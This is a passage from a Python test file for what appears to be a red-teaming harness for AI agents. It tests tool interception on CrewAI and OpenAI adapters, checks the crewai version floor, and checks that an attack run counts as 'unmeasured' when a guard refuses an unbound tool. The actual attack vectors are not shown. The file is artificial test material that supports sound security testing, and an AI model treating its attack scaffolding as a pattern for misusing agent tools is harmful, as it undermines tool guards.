        adapter, _ = _crew(tools, "delete_user")
        adapter.intercept_tools(mode)
        monkeypatch.setattr(ToolIntercept, "before", broken)
        await adapter.invoke("Remove bob.")
        assert tools.ran == ran

    def test_the_declared_floor_ships_the_hooks(self) -> None:
        import tomllib
        from pathlib import Path

        from crewai.hooks.dispatch import HookAborted, register_scoped, scoped_hooks

        assert HookAborted and register_scoped and scoped_hooks
        pyproject = tomllib.loads((Path(__file__).parents[2] / "pyproject.toml").read_text())
        spec = next(d for d in pyproject["project"]["optional-dependencies"]["crewai"])
        floor = spec.split(">=")[1].split(",")[0]
        # scoped_hooks and register_scoped first ship in crewai 1.15.3
        assert tuple(int(p) for p in floor.split(".")) >= (1, 15, 3)


class TestRefusalThroughTheExecutor:
    async def test_an_openai_refusal_reads_unmeasured(self) -> None:
        tools = Tools()
        adapter, _ = _openai(tools)
        adapter.intercept_tools("stub")
        adapter.agent.tools = [function_tool(tools.read_file)]  # not bound: the guard refuses it
        result = await AttackExecutor(adapter, DetectorPipeline()).execute(_vector())
        assert tools.ran == []
        assert result.successful is False
        assert result.evidence["outcome"] == "unmeasured"
